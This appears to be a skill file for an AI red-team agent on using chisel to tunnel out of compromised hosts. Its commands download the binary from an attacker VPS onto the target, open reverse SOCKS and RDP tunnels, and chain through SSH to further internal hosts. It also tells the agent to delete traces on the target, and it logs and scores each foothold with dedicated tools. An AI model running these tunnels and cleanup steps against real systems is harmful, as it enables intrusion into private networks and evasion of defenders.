---
name: chisel-tunnel
description: chisel tunnel: an HTTP/WebSocket-encapsulated multiplexed tunnel, the easiest to push through egress restrictions and reverse proxies
whenToUse: When suo5 does not apply (not a WebShell entry), the target can only egress over HTTP, or you need port forwarding or stable SOCKS
role: internal
enabled: true
---

# chisel (HTTP tunnel / port forwarding)

> **Load the VPS configuration first**: every `$REDTEAM_VPS_HOST` / `$VPS_USER` in this skill comes from the local configuration,
> written to `$DSH_HOME/.env` by `bash $DSH_HOME/redteam/setup.sh` on first run. Source it once before each command:
> ```bash
> set -a; . "$DSH_HOME/.env" 2>/dev/null || . "$HOME/.dsh/.env"; set +a
> VPS_USER="${REDTEAM_VPS_USER:-ubuntu}"; VPS="$REDTEAM_VPS_HOST"
> ```
> If it was never configured, run `setup.sh` once (skill `redteam-setup`); it also verifies SSH connectivity and the payload service.

`chisel` wraps TCP traffic in **HTTP/WebSocket**, so it **gets through egress policies that only allow 80/443 and through reverse proxies most easily**.
How it divides work with suo5:

| | suo5 | chisel |
| --- | --- | --- |
| Entry prerequisite | **Must have a WebShell** (HTTP channel) | **Only needs command execution** (just being able to run a binary) |
| Transport | HTTP long-lived connection (disguised as normal requests) | HTTP/WebSocket (upgrade) |
| Strength | enter the internal network from a web entry; the user can reuse it | enter from a shell/RCE entry; flexible port forwarding |
| Noise | Low (looks like ordinary web requests) | Low–medium (WebSocket is a bit more distinctive) |

**Selection rule**: WebShell available → prefer `suo5-tunnel`; only command execution/RCE, or you need precise port forwarding → use chisel.

## Local binaries

| File | Path |
| --- | --- |
| chisel (Linux amd64; the same binary is both server and client) | `$DSH_HOME/redteam/toolkit/chisel/chisel` (v1.12.0) |

Already synced to the VPS payload directory: `http://$REDTEAM_VPS_HOST:9100/` (the target can `curl` it directly).

## 1. Reverse SOCKS (most common: the target connects to us)

```bash
# 1) start the server on our VPS (run it in tmux so an SSH disconnect does not kill it)
tmux new -s chisel
$DSH_HOME/redteam/toolkit/chisel/chisel server -p 9443 --reverse --socks5
#    --reverse  lets clients register reverse tunnels
#    --socks5   enables the built-in SOCKS5 (that port works once the client connects)
#    optional hardening: --auth user:pass  add authentication so random scanners cannot use it
#    optional disguise: --backend http://127.0.0.1:80  forward web traffic to a local site

# 2) start the client on the target (through the existing RCE/command execution point; pull the binary up first)
curl -s http://$REDTEAM_VPS_HOST:9100/chisel -o /tmp/c && chmod +x /tmp/c
/tmp/c client $REDTEAM_VPS_HOST:9443 R:socks
#    R:socks = reverse SOCKS; once connected, port 1080 on the VPS is the internal SOCKS5 entry

# 3) reach the internal network from this machine through the VPS's SOCKS
proxychains4 -f runs/proxychains-1080.conf curl -s http://10.0.0.5/
#    put this in runs/proxychains-1080.conf: socks5 $REDTEAM_VPS_HOST 1080
#    ⛔ do not change the system /etc/proxychains4.conf; point -f at a temporary config under runs/
```

## 2. Reverse port forwarding (mapping out an internal port)

```bash
# target side: map internal 10.0.0.5:3389 to port 13389 on the VPS
/tmp/c client $REDTEAM_VPS_HOST:9443 R:13389:10.0.0.5:3389
# local: connecting directly to VPS:13389 reaches internal 3389
rdesktop $REDTEAM_VPS_HOST:13389
```

## 3. Forward SOCKS (the target can reach us, but we must actively connect into its internal network)

```bash
# start the server on the target side
/tmp/c server -p 9443 --socks5
# we start a client doing local forwarding
chisel client <target>:9443 1080:socks
# afterwards point proxychains at 127.0.0.1:1080
```

## 4. Multi-stage / chaining

```bash
# given an existing A tunnel (suo5 → 127.0.0.1:1080), use A to start chisel on internal host B
proxychains4 -f runs/proxychains-1080.conf \
  ssh user@10.0.0.6 "curl -s http://$REDTEAM_VPS_HOST:9100/chisel -o /tmp/c && chmod +x /tmp/c && nohup /tmp/c client $REDTEAM_VPS_HOST:9443 R:socks2 &"
# widen the reach one layer at a time; register a tunnel and its reachable subnets at every layer
```

## 5. Discipline and self-preservation

1. **Must run inside tmux / nohup**: the tunnel disappears when the session drops (`nohup ... &` or `tmux`).
2. **Add authentication on the server**: a chisel server on a public VPS gets its port scanned; add `--auth user:pass`, and `pkill` it when done.
3. **Port selection**: avoid 80/443 (they may be taken by other services on the VPS); use high ports like 9443/8443;
   **the VPS security group must allow them**.
4. **Clean up traces and files on the target**: `/tmp/c` can be deleted when done; do not place the binary at an obviously characteristic path.
5. **Do not pass off a proxy on your own VPS as a "foothold"**: the tunnel's `entry_kind` must state the target-side end (see below).

## 6. Output and persistence (mandatory)

1. **Register the tunnel with `redteam_tunnel_add`**, filling in every field:
   - `kind`: `chisel`;
   - `listen`: **the listening address the user can actually use** (e.g. `$REDTEAM_VPS_HOST:1080` or `127.0.0.1:1080`);
   - `entry`: the target-side entry (e.g. `/tmp/c client on 10.0.0.6 → VPS:9443`);
   - `reach`: **reachable subnets** (e.g. `10.0.0.0/24`; fill it in after actually testing, do not guess);
   - `entry_kind`: **must be `target-outbound`** (target reverse shell / chisel client running on the target), or
     `target-http` (through the target's WebShell), `target-agent` (through a process already controlled on the target);
     ⛔ a proxy only on your own VPS is `self-only` — **it will be marked "does not count as a foothold"**;
   - `command`: the full command text (both the server and the client part).
2. **Verify connectivity for real**: `curl --socks5-hostname <listen> http://<internal target>/` or `proxychains4 -f ... curl ...`;
   the tunnel only counts as established once it works; then write the status back with `redteam_session_check`.
3. **Scoring**: the tunnel reaches the internal network → `redteam_score_hit` (`boundary`, evidence = "tunnel address | reachable subnets | internal targets actually reached");
   lateral movement through it to other hosts → `server-host`.
4. **Deliver to the user**: give paste-ready configuration — `socks5://<listen>` (or `ssh -D` / frp mapped to the user's machine),
   state the listen address and port clearly, and note that this tunnel crosses the target boundary.
5. For each key action, `redteam_chain_add` (`stage_code=boundary-logical`), with the command text in `tool` and an output summary in `result`.
